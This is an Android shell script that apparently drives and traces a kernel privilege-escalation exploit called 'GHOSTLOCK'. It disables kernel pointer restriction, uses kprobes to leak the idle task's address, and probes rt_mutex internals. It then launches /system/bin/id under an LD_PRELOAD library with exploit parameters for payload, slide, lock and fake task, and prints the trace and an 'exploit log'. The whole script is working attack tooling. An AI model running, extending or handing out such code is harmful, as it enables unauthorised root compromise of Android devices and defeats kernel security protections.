#!/system/bin/sh
# usage: tb_full.sh <ZERO> <LOCK> <SCR>
ZERO=$1; LOCK=$2; SCR=$3
T=/sys/kernel/tracing
cd $T || exit 1
echo 0 > /proc/sys/kernel/kptr_restrict 2>/dev/null
echo 'p:fts finish_task_switch t=%x0' > kprobe_events || { echo add_fts_failed; exit 1; }
echo 1 > events/kprobes/fts/enable
echo 1 > tracing_on
echo > trace
sleep 1
IDLE=$(grep -m1 'fts:' trace | sed -E 's/.*t=(0x[0-9a-f]+).*/\1/')
echo "IDLE=$IDLE"
echo 0 > events/kprobes/fts/enable
sleep 1
echo > kprobe_events || { echo clear_failed; exit 1; }
echo 'p:rmw remove_waiter lock=%x0 waiter=%x1 node=+0(%x1):u64' > kprobe_events
echo 'p:apc rt_mutex_adjust_prio_chain task=%x0 orig=%x2 next=%x3' >> kprobe_events
cat kprobe_events
echo 1 > events/kprobes/rmw/enable
echo 1 > events/kprobes/apc/enable
echo 1 > tracing_on
echo > trace
cd /data/local/tmp
env GHOSTLOCK_NOKALLSYMS=1 GHOSTLOCK_SLIDE_ONLY=1 GHOSTLOCK_SLIDE=1000 \
    GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_LOCK=$LOCK GHOSTLOCK_P=$ZERO \
    GHOSTLOCK_C=$SCR GHOSTLOCK_TASK=$IDLE \
    LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 6 /system/bin/id \
    </dev/null >/dev/null 2>&1
sleep 1
echo "=== trace ==="
grep -E 'rmw:|apc:' $T/trace | tail -20
echo "=== exploit log ==="
tail -6 $(ls -t /sdcard/Download/log_*.txt 2>/dev/null | head -1) 2>/dev/null
